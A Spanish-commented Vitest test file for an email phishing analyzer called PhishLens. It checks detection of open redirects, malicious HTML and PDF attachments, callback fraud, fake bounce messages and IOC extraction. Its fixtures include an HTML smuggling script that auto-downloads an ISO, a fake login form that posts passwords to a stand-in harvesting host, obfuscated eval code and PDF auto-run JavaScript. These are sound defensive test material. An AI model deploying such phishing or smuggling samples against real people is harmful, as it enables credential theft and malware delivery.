/**
 * Detecciones añadidas en la 1.2.0 tras comparar PhishLens con otras herramientas:
 * redirecciones abiertas, contenido de adjuntos HTML/PDF, fraude telefónico,
 * falsos avisos de entrega e indicadores (IOC). Todos los datos son inventados.
 */
import { describe, expect, it } from 'vitest';
import { analyzeEmail } from '../../src/analyzers';
import { analyzeAttachment } from '../../src/analyzers/attachments';
import { findPhones } from '../../src/analyzers/content';
import { isPrivateIp, iocsToText } from '../../src/analyzers/iocs';
import { analyzeUrl, redirectTarget } from '../../src/analyzers/links';
import { parseEml } from '../../src/parser';
import { lookupLinks } from '../../src/ui/report';
import { inspectHtmlAttachment, inspectPdf } from '../../src/utils/attachment-content';
import { bytes, email } from '../helpers';

const ruleIds = async (e: ReturnType<typeof email>) => (await analyzeEmail(e)).findings.filter((f) => f.kind === 'risk').map((f) => f.rule);

describe('redirecciones abiertas', () => {
  it('desenvuelve la redirección de Google y analiza el destino final', () => {
    const r = analyzeUrl('https://www.google.com/url?q=https%3A%2F%2Fbancoaurora-acceso.top%2Flogin&sa=D');
    expect(r.finalUrl).toBe('https://bancoaurora-acceso.top/login');
    const rules = r.issues.map((i) => i.rule);
    expect(rules).toContain('links.open-redirect');
    expect(rules).toContain('links.risky-tld');
    expect(r.issues.find((i) => i.rule === 'links.risky-tld')?.message).toMatch(/Destino final/);
  });

  it('Google AMP y Bing con base64', () => {
    expect(redirectTarget('https://www.google.com/amp/s/sitio-falso.example/acceso')).toMatchObject({
      target: 'https://sitio-falso.example/acceso',
      abused: true,
    });
    const encoded = btoa('https://sitio-falso.example/x').replace(/=+$/, '');
    expect(redirectTarget(`https://www.bing.com/ck/a?!&&p=abc&u=a1${encoded}&ntb=1`)?.target).toBe('https://sitio-falso.example/x');
  });

  it('Safe Links de Microsoft se desenvuelve sin penalizar', () => {
    const r = analyzeUrl(
      'https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fwww.bancoaurora.example%2F&data=05',
      'www.bancoaurora.example',
    );
    expect(r.finalUrl).toBe('https://www.bancoaurora.example/');
    expect(r.issues.map((i) => i.rule)).not.toContain('links.open-redirect');
    expect(r.issues.map((i) => i.rule)).not.toContain('links.text-mismatch');
  });

  it('un enlace normal con parámetros no se toma por redirección', () => {
    expect(redirectTarget('https://tienda.example/buscar?q=zapatillas')).toBeNull();
    expect(redirectTarget('https://tienda.example/login?next=https://tienda.example/cuenta')).toBeNull();
  });
});

describe('adjuntos HTML y SVG', () => {
  const smuggler = `<html><body><script>
    var d = atob("${'QUFB'.repeat(1500)}");
    var b = new Blob([d], {type: "application/octet-stream"});
    var a = document.createElement("a"); a.href = URL.createObjectURL(b); a.download = "factura.iso"; a.click();
  </script></body></html>`;

  it('detecta HTML smuggling', () => {
    const r = inspectHtmlAttachment(bytes(smuggler));
    expect(r.issues.map((i) => i.rule)).toContain('attachments.html-smuggling');
  });

  it('detecta una página falsa de inicio de sesión con tu dirección', () => {
    const page = `<html><form action="https://recolector.example/p.php" method="post">
      <input type="email" value="ana@correo.example"><input type="password" name="p"></form></html>`;
    const r = inspectHtmlAttachment(bytes(page), 'ana@correo.example');
    expect(r.issues.filter((i) => i.rule === 'attachments.phish-page')).toHaveLength(2);
    expect(r.urls).toContain('https://recolector.example/p.php');
  });

  it('detecta redirecciones y código ofuscado', () => {
    const page = `<meta http-equiv="refresh" content="0; url=https://destino-falso.example/">
      <script>eval(unescape("%61%6c%65%72%74"))</script>`;
    const rules = inspectHtmlAttachment(bytes(page)).issues.map((i) => i.message);
    expect(rules.some((m) => m.includes('destino-falso.example'))).toBe(true);
    expect(rules.some((m) => m.includes('ofuscado'))).toBe(true);
  });

  it('un HTML inofensivo no da avisos', () => {
    const r = inspectHtmlAttachment(bytes('<html><body><h1>Menú del día</h1><a href="https://restaurante.example/">Web</a></body></html>'));
    expect(r.issues).toEqual([]);
  });

  it('se integra en el análisis del adjunto', async () => {
    const info = await analyzeAttachment('pago.html', 'text/html', bytes(smuggler));
    expect(info.issues.map((i) => i.rule)).toContain('attachments.html-smuggling');
  });
});

describe('adjuntos PDF', () => {
  it('detecta JavaScript, acciones automáticas y nombres ofuscados', () => {
    const pdf = bytes('%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /J#61vaScript (app.alert(1)) >> endobj\n%%EOF');
    const r = inspectPdf(pdf);
    expect(r.issues).toHaveLength(1);
    expect(r.issues[0]!.message).toMatch(/JavaScript.*al abrirlo/);
  });

  it('extrae los enlaces /URI', () => {
    const pdf = bytes('%PDF-1.4\n<< /A << /S /URI /URI (https://pdf-falso.example/pagar\\)) >> >>\n%%EOF');
    expect(inspectPdf(pdf).urls).toEqual(['https://pdf-falso.example/pagar)']);
  });

  it('un PDF normal no da avisos', () => {
    expect(inspectPdf(bytes('%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n%%EOF')).issues).toEqual([]);
  });

  it('los enlaces del PDF aparecen en la sección de enlaces', async () => {
    const pdf = btoa('%PDF-1.4\n<< /A << /S /URI /URI (https://bancoaurora-pago.top/x) >> >>\n%%EOF');
    const raw = [
      'From: Facturas <facturas@proveedor.example>',
      'To: ana@correo.example',
      'Subject: Factura',
      'Content-Type: multipart/mixed; boundary="b1"',
      '',
      '--b1',
      'Content-Type: text/plain; charset=utf-8',
      '',
      'Adjunto la factura.',
      '--b1',
      'Content-Type: application/pdf; name="factura.pdf"',
      'Content-Disposition: attachment; filename="factura.pdf"',
      'Content-Transfer-Encoding: base64',
      '',
      pdf,
      '--b1--',
      '',
    ].join('\r\n');
    const report = await analyzeEmail(parseEml(raw));
    const link = report.sections.links.data.links.find((l) => l.source === 'adjunto');
    expect(link?.host).toBe('bancoaurora-pago.top');
    expect(report.findings.map((f) => f.rule)).toContain('links.risky-tld');
  });
});

describe('fraude telefónico (callback)', () => {
  it('reconoce teléfonos y descarta números que no lo son', () => {
    expect(findPhones('Llama al +1 (808) 555-0142 o al 912 345 678.')).toEqual(['+1 (808) 555-0142', '912 345 678']);
    expect(findPhones('Pedido 20261209 · ref 1234567890123')).toEqual([]);
  });

  it('factura falsa con teléfono para cancelar', async () => {
    const e = email(
      ['From: Facturación <avisos.cuenta@correo-gratis.example>', 'To: ana@correo.example', 'Subject: Recibo de tu suscripción'],
      'Gracias por tu compra. Se ha cobrado un importe de 399,99 € por la renovación automática de tu suscripción antivirus. Si no reconoces este cargo, llama al +34 911 222 333 para cancelar.',
    );
    expect(await ruleIds(e)).toContain('content.callback');
  });

  it('una firma con teléfono no es fraude', async () => {
    const e = email(
      ['From: Laura <laura@empresa.example>', 'To: ana@correo.example', 'Subject: Reunión'],
      '¿Te va bien el jueves? Un saludo.\nLaura · Tel. 912 345 678',
    );
    expect(await ruleIds(e)).not.toContain('content.callback');
  });
});

describe('falso aviso de entrega', () => {
  it('multipart/report enviado por un remitente cualquiera', async () => {
    const e = email(
      ['From: "Ana" <soporte@aleatorio.example>', 'Return-Path: <rebotes@otro.example>', 'To: ana@correo.example', 'Subject: Comprueba tu cuenta'],
      'Tienes un premio pendiente.',
      'multipart/report; report-type=delivery-status; boundary="x"',
    );
    expect(await ruleIds(e)).toContain('headers.fake-bounce');
  });

  it('un rebote real de MAILER-DAEMON no salta', async () => {
    const e = email(
      ['From: Mail Delivery System <MAILER-DAEMON@mx.correo.example>', 'Return-Path: <>', 'To: ana@correo.example', 'Subject: Undelivered Mail Returned to Sender'],
      'This is the mail system.',
    );
    expect(await ruleIds(e)).not.toContain('headers.fake-bounce');
  });
});

describe('indicadores (IOC)', () => {
  it('extrae dominios, IP públicas, URL y direcciones sin incluir al destinatario', async () => {
    const e = email(
      [
        'Received: from mx.remitente.example (mx.remitente.example [198.51.100.7]) by mx.correo.example; Tue, 8 Dec 2026 10:00:00 +0000',
        'Received: from interno (interno [10.0.0.5]) by mx.remitente.example; Tue, 8 Dec 2026 09:59:59 +0000',
        'From: Banco <avisos@banco-falso.example>',
        'Reply-To: cobros@otro-falso.example',
        'To: ana@correo.example',
        'Subject: Aviso',
      ],
      'Entra en https://banco-falso.example/acceso?u=ana@correo.example',
    );
    const { iocs } = await analyzeEmail(e);
    expect(iocs.ips).toEqual(['198.51.100.7']);
    expect(iocs.emails).toEqual(['avisos@banco-falso.example', 'cobros@otro-falso.example']);
    expect(iocs.emails).not.toContain('ana@correo.example');
    expect(iocs.domains).toEqual(expect.arrayContaining(['banco-falso.example', 'otro-falso.example']));
    expect(iocs.urls).toHaveLength(1);
    expect(iocsToText(iocs)).toMatch(/# Dominios\n/);
  });

  it('no propone bloquear dominios de correo gratuito', async () => {
    const { iocs } = await analyzeEmail(email(['From: Banco <banco.avisos@gmail.com>', 'To: ana@correo.example', 'Subject: Aviso']));
    expect(iocs.emails).toEqual(['banco.avisos@gmail.com']);
    expect(iocs.domains).not.toContain('gmail.com');
  });

  it('IP privadas y enlaces de consulta seguros', () => {
    expect(isPrivateIp('192.168.1.1')).toBe(true);
    expect(isPrivateIp('172.20.0.1')).toBe(true);
    expect(isPrivateIp('203.0.113.9')).toBe(false);
    expect(lookupLinks('domain', 'banco-falso.example')[0]!.url).toBe('https://www.virustotal.com/gui/domain/banco-falso.example');
    expect(lookupLinks('domain', 'no es un dominio/../x')).toEqual([]);
    expect(lookupLinks('sha256', 'abc')).toEqual([]);
  });
});
